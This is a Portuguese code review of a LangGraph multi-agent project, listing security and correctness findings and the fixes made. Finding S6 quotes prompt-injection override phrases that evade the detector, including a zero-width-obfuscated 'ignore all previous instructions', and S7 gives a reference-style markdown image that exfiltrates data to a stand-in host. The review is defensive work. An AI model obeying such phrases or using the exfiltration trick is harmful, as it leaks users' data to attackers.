# Revisão do código do projeto 2 (2026-12-17)

Revisão estática de tudo o que o projeto 2 acrescentou (`git diff main..HEAD` na branch
`feature/langgraph-multi-agent-supervisor`, commit de base `5beeca8`): grafo de agente único, supervisor multiagente,
A2A, governança, Agent Server, observabilidade, interface, Compose e documentação. Cada achado foi conferido no código.
A suíte offline passou inteira antes das correções de documentação: 694 testes
([log](../evidence/langgraph/2026-12-17-revisao-offline-suite.log)).

Nesta revisão só a documentação foi corrigida (docs, diários, README, `.env.example`, ajuda do Makefile e docstrings que
contradiziam o código). Numa segunda rodada, no mesmo dia, foram corrigidos S1, S2, S3 e S15 (seção 5); os demais
continuam abertos.

## 1. Segurança e configuração

| # | Gravidade | Onde | Problema | Cenário |
|---|---|---|---|---|
| S1 ✅ | Alta | `.env.example`, `app/platform/auth.py` (`resolve_user`) | O exemplo dava o mesmo token a `REVIEWER_TOKENS` e `PLATFORM_API_TOKENS`; `resolve_user` confere revisores primeiro | Quem copiava o `.env.example` transformava todo cliente em revisor: retoma pausas, usa `command`, escreve estado. **Exemplo corrigido** (placeholders diferentes); o servidor ainda não recusa tokens repetidos nem placeholders |
| S2 ✅ | Alta | `compose.yaml` (serviço `postgres`) | PostgreSQL publicado em todas as interfaces (`5433`), superusuário `postgres`, senha padrão `troque-esta-senha`; todos os serviços usam o superusuário | Quem alcança a porta lê ou altera threads e checkpoints do Agent Server sem passar pelo `auth.py` (pode, por exemplo, editar um checkpoint para pular `human_review`) |
| S3 ✅ | Alta/média | `app/a2a/server.py`, `compose.yaml` (porta 8001) | O endpoint JSON-RPC do Research Agent não tem autenticação e é publicado no host | Tarefas falsas ocupam os 2 slots (`A2A_MAX_CONCURRENT_TASKS`) e toda delegação real recebe `limit_exceeded`; registros de auditoria forjados para qualquer `thread_id`; `tasks/get` lê resultados de pesquisa |
| S4 | Média/alta | `human_review.py` (`proposed_answer`), `streaming.py`, `GET /multi-agent/threads/{id}/review` | O rascunho em revisão vai no SSE de quem perguntou e é lido sem token; no Agent Server, o dono da thread lê o estado | O solicitante lê uma resposta contradita que o revisor depois rejeita. Documentado em [human-in-the-loop.md](human-in-the-loop.md) §2 |
| S5 | Média | `app/graph/multi_agent/intake.py` | As guardas do commit `945a8b4` (`strip_injection`, limpeza do histórico, retirada de imagens) só existem no agente integrado; o supervisor roda só `check_request_scope` e a resposta final não tem imagens retiradas | Injeção direta chega aos modelos do supervisor; a interface renderiza a resposta com `st.markdown` |
| S6 | Média | `app/governance/untrusted.py` | Sem normalização Unicode nem remoção de caracteres de formatação; sinônimos em português não cobertos | Passam sem detecção: `Ig\u200bnore all previous instructions`, letras de largura total, "Desconsidere as orientações anteriores", "Esqueça tudo o que foi dito antes" |
| S7 | Média/baixa | `app/integrated/service.py` (`MARKDOWN_IMAGE`) | Só pega imagem inline | `![a][r]` + `[r]: http://host/?d=...` passa: exfiltração pela imagem que a interface carrega |
| S8 | Média | `app/a2a/server.py`, `app/governance/policy.py` | `asyncio.wait_for` sobre `to_thread` libera o slot no timeout, mas a thread continua; o pool de 8 workers das ferramentas é compartilhado e conta tempo de fila no timeout | Tarefas lentas acumulam threads sem limite; 8 ferramentas travadas fazem toda chamada seguinte "estourar" o tempo |
| S9 | Média/baixa | `Dockerfile.agent-server`, `compose.yaml` | Agent Server como root, `./data` montado com escrita, `.env` inteiro em todos os serviços (`env_file`) | O Research Agent recebe `REVIEWER_TOKENS`, `PLATFORM_API_TOKENS` e `LANGSMITH_API_KEY` sem precisar |
| S10 | Média | `app/api/multi_agent_routes.py` (`/monitor`, `/audit`, GET `/review`) | A API não tem autenticação; `/monitor` lista os ids das sessões com execução ativa | Com os ids, qualquer cliente lê auditoria e revisões pendentes de outras sessões ou posta runs nelas |
| S11 | Baixa/média | `app/platform/auth.py` (`guard_state_write`) | Cliente pode mudar `metadata.owner` de uma thread própria | Thread com histórico plantado aparece na lista da vítima e vira contexto da próxima pergunta dela |
| S12 | Baixa | `app/platform/assistants.py` | O assistant padrão do servidor (`{}`) segue `HITL_MODE`; com `off`, cliente roda sem revisão | Contradiz a regra de que assistants sem revisão são só de operadores |
| S13 | Baixa | `app/platform/auth.py` (`on_thread_create`) | Não devolve o filtro de dono (a verificar no `langgraph-api`) | Com `thread_id` escolhido pelo cliente e `if_exists="do_nothing"`, o servidor pode devolver thread alheia (UUIDs tornam difícil) |
| S14 | Baixa | `app/observability/tracing.py` (`session_tag`) | SHA-256 sem sal, 12 hex; nomes de revisor têm pouca entropia | Dicionário reverte o "hash" do revisor nos traces |
| S15 ✅ | Baixa | `app/a2a/client.py` | O cliente envia para a URL anunciada no Agent Card, não para `RESEARCH_A2A_URL` | Card falso redireciona o envelope (contexto da conversa) para outro host |
| S16 | Baixa | `ui/app.py` (`event_line`) | Mensagens de progresso, que trazem texto de status vindo do A2A, são renderizadas com `unsafe_allow_html=True` | Research Agent falso (ver S3) injeta HTML na interface |

## 2. Correção e robustez

| # | Gravidade | Onde | Problema | Cenário |
|---|---|---|---|---|
| C1 | Média | `app/graph/checkpointer.py` (`delete_session_threads`) | Nenhuma rota chama a função | `DELETE /conversations/{id}` apaga SQLite e Mem0 e deixa os checkpoints, com mensagens, observações e evidência (retenção de dados) |
| C2 | Média | `app/graph/memory.py`, checkpointer | `messages` só cresce no estado; cada super-step grava uma cópia | O arquivo de checkpoints cresce mais que linearmente com a sessão; `get_state` fica lento |
| C3 | Média | `app/graph/multi_agent/delegation.py` (`LocalResearchRunner`) | Não converte exceções em `ResearchDelegationError`, ao contrário do A2A | Erro do Ollama ou `GraphRecursionError` derruba o turno com resposta segura em vez de lacuna + escalonamento; na avaliação, o exemplo vira `errored` e sai das médias |
| C4 | Média | `app/graph/multi_agent/supervisor.py` (status do turno) | O status vem da última delegação, não da tentativa escolhida | Tentativa 1 entregue, revisão falha por timeout A2A: relatório `FAILED` com resposta real e motivo "dados essenciais não foram obtidos" falso |
| C5 | Média | `app/graph/multi_agent/streaming.py`, `service.py` | Timeout só checado entre chunks | Chamada lenta passa do lease (`RUN_TIMEOUT_S + 60`) e um segundo run entra na mesma thread; timeout no chunk do interrupt deixa revisão pendente com resposta de falha ao usuário; timeout no último chunk descarta a resposta pronta |
| C6 | Média | `app/knowledge/pgvector_store.py` (`build_pgvector`) | O manifesto é gravado ao criar a coleção, antes de inserir os documentos | Ingestão que falha no meio deixa coleção parcial com manifesto válido; buscas durante a reindexação veem coleção vazia |
| C7 | Média/baixa | `builder.py`, `reflexion.py`, `supervisor.py` | Padrões de argumento vêm de `ConversationSettings()`/`GraphSettings()` avaliados na importação | `CONTEXT_BUDGET_TOKENS` não muda nenhum grafo (fica 3000); `GRAPH_REFLEXION_MAX_REFLECTIONS` só vale se passado explicitamente |
| C8 | Baixa/média | `app/graph/reflexion.py` (`evaluate_final_answer`), `nodes.py` | Quando a resposta inicial é escolhida após uma revisão, `finalize` ainda marca correção tentada e conta as ferramentas da revisão descartada | Falha de ferramenta na revisão descartada vira `partial` e limitação da resposta entregue |
| C9 | Baixa/média | `app/verification/evidence.py` | Linhas SQL sem coluna de símbolo recebem todos os ativos dos parâmetros | `WHERE symbol IN ('BTC','ETH')`: preço do BTC serve de evidência para afirmação sobre o ETH |
| C10 | Baixa | `app/evaluation/multi_agent_evaluators.py` | `STATUS_RANK` diferente do de `app/graph/reflexion.py` (contradito × falha de verificação invertidos) | `revision_effective` pontua como melhora o que o supervisor considera piora |
| C11 | Baixa | `app/evaluation/runner.py` (`by_granularity`) | Média de todas as notas brutas, não média das médias por avaliador | Avaliadores aplicados a mais exemplos dominam o número da granularidade |
| C12 | Baixa | `supervisor.py` (`INJECTION_IN_EVIDENCE`) | Motivo repetido a cada tentativa | `escalation` com duplicatas no evento `final` |
| C13 | Baixa | `app/graph/multi_agent/service.py` (`MultiAgentRunRequest`) | `min_length` checado antes da limpeza | Pergunta só com espaços ou caracteres de controle roda o grafo com texto vazio (o Agent Server recusa) |
| C14 | Baixa | `app/config.py` | `GRAPH_CHECKPOINT_DB_PATH`/`AUDIT_DB_PATH` vazios viram `""`; `A2A_POLL_INTERVAL_S=0` não é recusado | Caminho vazio aponta para o diretório do projeto e o SQLite falha; intervalo 0 faz laço ocupado |

## 3. Documentação corrigida nesta revisão

- README raiz: Compose sobe PostgreSQL e Research Agent; padrão `VECTOR_BACKEND=pgvector`; execução fora do Docker
  exige `VECTOR_BACKEND=chroma`/`PGVECTOR_DSN` e `RESEARCH_TRANSPORT=local`; passos do Agent Server (`LANGSMITH_API_KEY`,
  `ingest-pg`, `platform-ui`); árvore de diretórios; atalhos e variáveis do projeto 2; `DELETE /conversations` não apaga
  checkpoints; Mem0 fora do supervisor servido; `docker compose up` sobe o Agent Server desde `5beeca8`.
- `docs/projeto-2-langgraph/`: estado das Etapas 6 e 7 ([reasoning-strategies.md](reasoning-strategies.md),
  [langgraph-persistence.md](langgraph-persistence.md), [langgraph-memory-management.md](langgraph-memory-management.md),
  [langgraph-architecture.md](langgraph-architecture.md)); módulos, Mem0, checkpointer e Stage 4 em
  [multi-agent-architecture.md](multi-agent-architecture.md); `HITL_MODE=on_risk` e riscos posteriores ao Stage 3 em
  [risk-assessment.md](risk-assessment.md); `integrated_agent` e limites dos padrões de injeção em
  [security-governance.md](security-governance.md); `multitask_strategy`, tokens, PostgreSQL e A2A expostos em
  [deployment-agent-server.md](deployment-agent-server.md); visibilidade do rascunho em
  [human-in-the-loop.md](human-in-the-loop.md); contagem de testes em
  [orchestrator-comparison-autogen.md](orchestrator-comparison-autogen.md) (33); notas datadas em
  [multi-agent-evolution-final-report.md](multi-agent-evolution-final-report.md); índice com o piloto garak e esta revisão.
- Diários e relatório: [Report/README.md](../../Report/README.md) (Etapas 6 e 7, mudanças no código do projeto 1),
  [Report/projeto-2-langgraph/README.md](../../Report/projeto-2-langgraph/README.md) (escopo, branches, datas),
  nota sobre o perfil `platform` no diário da Etapa 20, resultado do garak depois das guardas e contagem de testes
  em `09-conclusao.md`.
- `.env.example` (tokens distintos, variáveis faltantes), `requirements.txt` (referência a doc inexistente e Supabase),
  ajuda do `make clean-data`, docstrings de `checkpointer.py`, `run.py`, `reflexion.py`, `delegation.py`, `events.py`,
  `supervisor.py`, `service.py`, `knowledge_tool.py` e `agents/factory.py`.

O `final-report.md` e o PDF foram regenerados (`make report-p2`); `verify_report_numbers_p2.py` confere 26 de 26.

## 4. Ordem sugerida de correção

1. ~~S1, S2, S3~~ (corrigidos, seção 5).
2. S4 (rascunho só para o revisor) e S10 (autenticação nas rotas `/multi-agent`).
3. C1 (apagar checkpoints com a conversa) e C3/C4/C5 (falhas de delegação e timeout).
4. S5–S7 (guardas de injeção no supervisor, normalização Unicode, imagens por referência).
5. O restante.

## 5. Correções de 2026-12-17 (segunda rodada)

| Achado | Correção | Teste |
|---|---|---|
| S1 | `validate_secrets` (`app/config.py`), chamado por `get_governance_settings`: o mesmo token em `REVIEWER_TOKENS` e `PLATFORM_API_TOKENS`, ou um valor de exemplo (`troque-...`, `changeme`) em qualquer segredo, recusa a configuração na partida da API, do Research Agent e do Agent Server. A mensagem cita o cliente, nunca o token. `.env.example` com segredos vazios; `make env` (`scripts/init_env.py`) gera valores aleatórios, sem sobrescrever os existentes, e grava o `.env` com permissão 600 | `test_secrets_shared_between_client_and_reviewer_or_left_as_examples_are_refused` |
| S2 | PostgreSQL publicado só em `127.0.0.1`; `POSTGRES_PASSWORD` sem padrão no Compose (vazio: volume novo não é criado e conexões falham); `make postgres-password` aplica a senha do `.env` a um volume criado com a antiga. Demais portas em `${HOST_BIND:-127.0.0.1}` | `docker compose config` |
| S3 | Segredo `A2A_AUTH_TOKEN`: o servidor A2A não sobe sem ele; middleware exige `Authorization: Bearer` (tempo constante) em tudo fora do Agent Card e de `/health`, com 401 e `WWW-Authenticate`; o card anuncia o esquema `bearer`; o cliente envia o token em todo pedido. Porta 8001 só em `127.0.0.1` | `test_server_refuses_to_start_without_a2a_token`, `test_jsonrpc_requires_the_shared_token_but_card_and_health_are_public`, `test_client_with_wrong_token_gets_a_typed_failure` |
| S15 | `validate_card(card, expected_url)`: toda interface anunciada precisa apontar para `RESEARCH_A2A_URL`; senão `invalid_card`, sem enviar a tarefa nem o token | `test_card_pointing_elsewhere_is_rejected_before_sending_the_token` |

Ainda aberto nessa área: papéis do PostgreSQL por banco (todos os serviços usam o superusuário), token A2A estático e
sem TLS, `env_file` entregando o `.env` inteiro a todos os serviços (S9).

Também corrigido: `make test`, `test-network` e `test-integration` rodavam o código copiado na imagem, não o da árvore
de trabalho (sem bind mount), e passavam sem testar mudanças não reconstruídas. Agora montam o diretório em `/app`.
